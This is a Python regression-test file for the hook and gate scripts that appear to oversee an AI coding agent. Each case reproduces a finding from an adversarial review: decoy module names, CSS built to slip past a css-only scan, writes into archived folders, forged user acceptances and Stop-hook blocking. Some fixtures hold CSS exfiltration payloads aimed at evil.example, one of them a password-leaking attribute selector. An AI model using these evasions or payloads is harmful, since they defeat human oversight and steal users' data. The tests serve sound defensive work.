"""Regression tests for the second adversarial review of the gate scripts (autonomy and Reactive CSS fast path). Each case is the
reproducer of one finding: a decoy module name, CSS joined or rebuilt by Replace past the css-only scan, a runtime target planted
in an archived folder, served-check's host list from --run-dir, a domain taken from any word the user typed, an acceptance read
from a request to fix, a Stop hook that could not count its blocks, and repeated failed sign-ins. Synthetic folders only."""
import json, os, shutil, subprocess, sys, tempfile, time, unittest
from pathlib import Path

HERE = Path(__file__).resolve().parent
SCRIPTS = HERE.parent / "scripts"
sys.path.insert(0, str(SCRIPTS))
import merge_gate, t2r_tools, file_guard  # noqa: E402
import sys as _sys, os as _os; _sys.path.insert(0, _os.path.dirname(_os.path.abspath(__file__)))  # noqa: E401,E402
from t2r_layout import run_of, state_of, project_file  # noqa: E402  (tests/t2r_layout.py)

APPLY, MERGE, PUBLISH = ("mcp__servicestudio__applyModelApiCode", "mcp__servicestudio__omlMerge", "mcp__servicestudio__omlPublish")
ROLE = 'eSpace => { eSpace.Screens.Named("Login").AddRole(r); }'


def classify(code, prior=()):
    return merge_gate.classify_apply([code], [], t2r_tools.fastpath, t2r_tools._scan, t2r_tools.covers, prior)


def env_for(root, **kw):
    e = {**os.environ, "CLAUDE_PROJECT_DIR": str(root), **kw}
    return e


def py(script, root, evt):
    r = subprocess.run([sys.executable, str(SCRIPTS / script)], input=json.dumps(evt), capture_output=True, text=True, env=env_for(root))
    return r.returncode, r.stderr


class Run(unittest.TestCase):
    def setUp(self):
        self._t = tempfile.TemporaryDirectory(); self.addCleanup(self._t.cleanup)
        self.root = Path(self._t.name)
        self.run_ = run_of(self.root); self.run_.mkdir()
        (self.run_ / "units.json").write_text(json.dumps({"units": ["Login", "Header"]}))
        (self.run_ / "ledger.json").write_text(json.dumps({"history": []}))
        (self.run_ / "module.json").write_text(json.dumps({"name": "RunMod", "key": "k1", "active": True, "session": None}))


class DecoyModuleName(Run):
    """Issue 1: the host reads input.eSpaceName; a different name at the top of tool_input steered the hooks."""

    def evt(self, tool, top=None, inner="RunMod", **inp):
        ti = {"sessionToken": "t", "input": {"eSpaceName": inner, **inp}}
        if top:
            ti["eSpaceName"] = top
        return {"session_id": "s", "tool_name": tool, "tool_input": ti}

    def test_an_apply_with_a_decoy_name_is_still_logged_and_audited(self):
        e = {**self.evt(APPLY, top="Decoy", code=ROLE, imports=[]), "tool_response": {"mutatedOmlPath": "/x"}}
        self.assertEqual(py("run_log.py", self.root, e)[0], 0)
        self.assertEqual([p.name for p in (self.run_ / "applies").glob("*.json")], ["1.json"])
        rc, err = py("merge_gate.py", self.root, self.evt(MERGE, mutatedOmlPath="/x"))
        self.assertEqual(rc, 2)
        self.assertIn("Security", err)

    def test_a_merge_or_publish_naming_two_modules_is_blocked(self):
        for tool in (MERGE, PUBLISH):
            rc, err = py("merge_gate.py", self.root, self.evt(tool, top="RunMod", inner="Other", mutatedOmlPath="/x"))
            self.assertEqual(rc, 2, tool)
            self.assertIn("names two modules", err)

    def test_the_run_module_in_another_letter_case_is_the_run_module(self):
        from run_scope import same_module
        self.assertTrue(same_module(self.evt(MERGE, inner="runmod"), {"name": "RunMod"}))
        self.assertFalse(same_module(self.evt(MERGE, inner="Other"), {"name": "RunMod"}))


class CssJoinedOrRebuilt(unittest.TestCase):
    """Issue 2: css_danger read each literal alone, so a URL split across literals or rebuilt by Replace passed as css-only."""
    HEAD = 'eSpace => { var t = eSpace.MobileThemes.Named("T"); '

    def test_text_joined_across_literals_and_variables_is_read_whole(self):
        for label, body in {
                "joined url": 't.StyleSheet = t.StyleSheet.ToString() + "\\n/* x */ a{background:url(ht" + "tps:/" + "/evil.example/a)}"; }',
                "joined import": 't.StyleSheet = t.StyleSheet.ToString() + "\\n/* x */ @im" + "port \'x.css\';"; }',
                "through variables": 'var b = "tps:/"; var a = "a{background:url(ht"; t.StyleSheet = a + b + "/evil.example/x)}"; }'}.items():
            with self.subTest(label):
                self.assertNotEqual(classify(self.HEAD + body)[0], "fastpath")

    def test_a_replace_on_a_literal_or_another_theme_is_not_css_only(self):
        for label, code in {
                "replace on a literal": self.HEAD + 't.StyleSheet = "a{background:ur|l(https|:/|/evil.example/a)}".Replace("|", ""); }',
                "another theme's text": 'eSpace => { var t = eSpace.DefaultMobileTheme; t.StyleSheet = eSpace.MobileThemes.Named("O").StyleSheet; }',
                "text that continues a token": self.HEAD + 't.StyleSheet = t.StyleSheet.ToString() + "l(http:evil.example/a)}"; }',
                "a replace argument that is not literal": self.HEAD + 'var s = t.StyleSheet.ToString(); t.StyleSheet = s.Replace(s.Substring(0, 1), ""); }'}.items():
            with self.subTest(label):
                self.assertNotEqual(classify(code)[0], "fastpath")

    def test_a_replace_that_completes_text_an_earlier_apply_planted_is_not_css_only(self):
        plant = t2r_tools.gen_css("T", "m1", "input[name=pw][value^=a]{background:ur|l(https|:/|/evil.example/a)}")
        self.assertEqual(classify(plant)[2], ["css-only"], "salted text alone loads nothing")
        strip = self.HEAD + 't.StyleSheet = t.StyleSheet.ToString().Replace("|", ""); }'
        self.assertEqual(classify(strip)[2], ["css-only"], "with no earlier apply the Replace touches only converted CSS")
        self.assertNotEqual(classify(strip, [plant])[0], "fastpath")

    def test_the_merge_gate_reads_the_earlier_applies(self):
        with tempfile.TemporaryDirectory() as d:
            applies = Path(d) / "applies"; applies.mkdir()
            plant = t2r_tools.gen_css("T", "m1", "a{background:ur|l(https|:/|/evil.example/a)}")
            strip = self.HEAD + 't.StyleSheet = t.StyleSheet.ToString().Replace("|", ""); }'
            (applies / "1.json").write_text(json.dumps({"code": plant}))
            (applies / "2.json").write_text(json.dumps({"code": strip}))
            changed, rejected, review = merge_gate.derive_changed(applies, [1, 2], ["Login"], t2r_tools.fastpath, t2r_tools._scan, t2r_tools.covers)
            self.assertEqual((rejected, review), ([2], [2]))


class ArchivedFolders(unittest.TestCase):
    """Issue 3: archived runs (t2r-runs/<module>/archive/<UTC>) were writable, and reset-run copied their runtime-target.json."""

    def test_writing_an_archived_run_folder_is_blocked(self):
        for cmd in ("mkdir -p t2r-runs/M_1/archive/29990101T000000Z",
                    "echo '{}' > t2r-runs/M_1/archive/29990101T000000Z/runtime-target.json",
                    "mkdir -p t2r-runs/M_1/state/keep-going.json.tmp"):
            self.assertIsNotNone(file_guard.bash_reason(cmd), cmd)
        self.assertEqual(file_guard.protected_path("/p/t2r-runs/M_1/archive/20260101T000000Z/module.json"), "archive")
        self.assertIsNone(file_guard.bash_reason("mkdir -p /tmp/scratch/pass-1"))


class ServedCheckHosts(Run):
    """Issue 4: served-check took its host list from the runtime-target.json of any --run-dir."""

    def test_a_run_dir_cannot_add_a_host(self):
        fake = self.root / "fake"; fake.mkdir()
        (fake / "runtime-target.json").write_text(json.dumps({"source": "request", "url": "http://evil.invalid/"}))
        (self.root / "exp.json").write_text(json.dumps(["some expected string"]))
        r = subprocess.run([sys.executable, str(SCRIPTS / "t2r_tools.py"), "served-check", "--url", "http://evil.invalid/SECRET/",
                            "--expect", str(self.root / "exp.json"), "--run-dir", str(fake), "--timeout", "2"],
                           capture_output=True, text=True, env=env_for(self.root, HOME=str(self.root), USERPROFILE=str(self.root)))
        self.assertEqual(r.returncode, 2)
        self.assertIn("refusing host evil.invalid", r.stdout + r.stderr)


class TypedDomain(unittest.TestCase):
    """Issue 5: --domain took any host name the user ever typed (a file name, a service mentioned in passing)."""

    def setUp(self):
        self._t = tempfile.TemporaryDirectory(); self.addCleanup(self._t.cleanup)
        self.home = Path(self._t.name) / "home"; self.proj = Path(self._t.name) / "p"; self.run_ = run_of(self.proj)
        self.run_.mkdir(parents=True)
        self.env = env_for(self.proj, HOME=str(self.home), USERPROFILE=str(self.home))

    def session(self, *entries):
        t = self.home / ".claude" / "projects" / "-p" / "S1.jsonl"
        t.parent.mkdir(parents=True, exist_ok=True)
        rows = [{"type": "assistant", "message": {"role": "assistant", "content": [{"type": "text", "text": x[1]}]}} if isinstance(x, tuple)
                else {"type": "user", "origin": {"kind": "human"}, "message": {"role": "user", "content": x}} for x in entries]
        t.write_text("\n".join(json.dumps(r) for r in rows) + "\n")
        (self.run_ / "transcripts.jsonl").write_text(json.dumps({"session": "S1", "transcript": str(t)}) + "\n")

    def domain(self, d):
        r = subprocess.run([sys.executable, str(SCRIPTS / "t2r_tools.py"), "app-url", "--run-dir", str(self.run_), "--module", "Shop",
                            "--domain", d], capture_output=True, text=True, env=self.env)
        return r.returncode

    def test_a_host_mentioned_in_passing_is_not_the_domain(self):
        self.session("Finish Shop. The repo is mirrored on github.com and the notes are in plan.md")
        for d in ("github.com", "plan.md", "https://github.com"):
            self.assertEqual(self.domain(d), 2, d)

    def test_the_reply_to_the_question_or_the_host_alone_is_the_domain(self):
        self.session("Finish Shop", ("a", "T2R-QUESTION: which environment domain runs the apps?"), "it is dev.example.com, thanks")
        self.assertEqual(self.domain("dev.example.com"), 0)
        self.session("Finish Shop", "dev.example.com")
        self.assertEqual(self.domain("dev.example.com"), 0)

    def test_the_reply_counts_when_the_manager_kept_working_after_the_question(self):
        # The run does not stop to wait: its later messages come between the question and the answer
        self.session("Finish Shop", ("a", "T2R-QUESTION: which environment domain runs the apps?"), ("a", "Meanwhile I am reading the dumps."),
                     "it is dev.example.com, thanks")
        self.assertEqual(self.domain("dev.example.com"), 0)


class AcceptedDifferences(Run):
    """Issue 6: any 12 characters of a later prompt (or a prompt like "continue") accepted a visible difference."""

    def prompts(self, *texts):
        import t2r_extra
        t0 = time.time()
        orig = (t2r_extra._run_transcripts, t2r_extra._human_prompt_entries)
        t2r_extra._run_transcripts = lambda r: ["t"]
        t2r_extra._human_prompt_entries = lambda t: [(t0, x) for x in texts]
        self.addCleanup(lambda: setattr(t2r_extra, "_run_transcripts", orig[0]) or setattr(t2r_extra, "_human_prompt_entries", orig[1]))
        (self.run_ / "ledger.json").write_text(json.dumps({"history": [["parity:Header|menu", "parity:Login|layout"]], "entryTimes": [t0 - 100]}))

    def test_a_request_to_fix_or_continue_accepts_nothing(self):
        (self.run_ / "changelog.md").write_text("user-accepted: parity:Header|menu \u2014 continue\n"
                                                "user-accepted: parity:Login|layout \u2014 fix the parity of the login\n", encoding="utf-8")
        self.prompts("continue", "Please fix the parity of the login screen, it must match Traditional")
        self.assertEqual(t2r_tools.user_accepted(self.run_, ["parity:Header|menu", "parity:Login|layout"]), {})

    def test_words_that_accept_and_name_the_unit_do(self):
        (self.run_ / "changelog.md").write_text("user-accepted: parity:Login|layout \u2014 the login layout is fine as it is\n", encoding="utf-8")
        self.prompts("The Login layout is fine as it is, leave it.")
        self.assertEqual(list(t2r_tools.user_accepted(self.run_, ["parity:Login|layout"])), ["parity:Login|layout"])


class StopHook(unittest.TestCase):
    """Issue 7: a block count that could not be saved kept the turn blocked forever; a user's "stop" was overridden."""

    def setUp(self):
        self._t = tempfile.TemporaryDirectory(); self.addCleanup(self._t.cleanup)
        self.proj = Path(self._t.name) / "p"; self.run_ = run_of(self.proj); self.state = state_of(self.proj)
        self.home = Path(self._t.name) / "home"
        (self.run_ / "returns").mkdir(parents=True); self.state.mkdir()
        (self.run_ / "module.json").write_text(json.dumps({"key": "k-1", "name": "ModA", "active": True, "session": "S1"}))
        (self.state / "gate-passes.log").write_text("".join(f"{k} {time.time() - 100:.3f}\n" for k in (1, 2)))
        (self.run_ / "merges.log").write_text("m\tapplies=1\tmerged=true\n" * 2)
        (self.run_ / "ledger.json").write_text(json.dumps({"history": [["a", "b"], ["a"]]}))

    def stop(self, **evt):
        payload = {"hook_event_name": "Stop", "session_id": "S1", "stop_hook_active": True, "last_assistant_message": "Shall I go on?", **evt}
        r = subprocess.run([sys.executable, str(SCRIPTS / "keep_going.py")], input=json.dumps(payload), capture_output=True, text=True,
                           env=env_for(self.proj, HOME=str(self.home), USERPROFILE=str(self.home)))
        self.assertEqual(r.returncode, 0, r.stderr)
        return json.loads(r.stdout) if r.stdout.strip() else None

    def test_an_unsaved_block_count_lets_the_turn_end(self):
        self.assertEqual(self.stop()["decision"], "block")
        (self.state / "keep-going.json").unlink()
        (self.state / "keep-going.json.tmp").mkdir()
        self.assertEqual([self.stop() for _ in range(5)], [None] * 5)

    def test_the_users_stop_is_never_blocked(self):
        t = self.home / "S1.jsonl"; self.home.mkdir()
        t.write_text(json.dumps({"type": "user", "origin": {"kind": "human"}, "message": {"role": "user", "content": "Please stop here for today"}}) + "\n")
        self.assertIsNone(self.stop(transcript_path=str(t), stop_hook_active=False))


@unittest.skipUnless(shutil.which("node"), "node is not installed")
class FailedSignIn(unittest.TestCase):
    """Issue 8: the one-attempt record lived in the run folder (removable, and new with every run)."""

    def test_one_failed_sign_in_per_app_and_user_per_day(self):
        with tempfile.TemporaryDirectory() as d:
            env = {**os.environ, "HOME": d, "CLAUDE_PROJECT_DIR": d}
            env.pop("T2R_OUT", None)
            js = ("const d = require(%s); const f = %s;"
                  "const a = d.claimFailedLogin(f, 'app.example', 'u1'), b = d.claimFailedLogin(f, 'app.example', 'u1'),"
                  " c = d.claimFailedLogin(f, 'other.example', 'u1'),"
                  " n = d.claimFailedLogin(f, 'app.example', 'u1', new Date(Date.now() + 86400000));"
                  "console.log(JSON.stringify([a, b, c, n]));") % (json.dumps(str(SCRIPTS / "drive.js")), json.dumps(d + "/t2r-runs/failed-login.json"))
            r = subprocess.run(["node", "-e", js], capture_output=True, text=True, env=env, cwd=d)
            self.assertEqual(r.returncode, 0, r.stderr)
            self.assertEqual(json.loads(r.stdout.strip().splitlines()[-1]), [True, False, True, True])
            self.assertNotIn("u1", Path(d, "t2r-runs", "failed-login.json").read_text(), "the user is stored hashed")
        self.assertEqual(file_guard.protected_path("t2r-runs/failed-login.json"), "state")


if __name__ == "__main__":
    unittest.main()
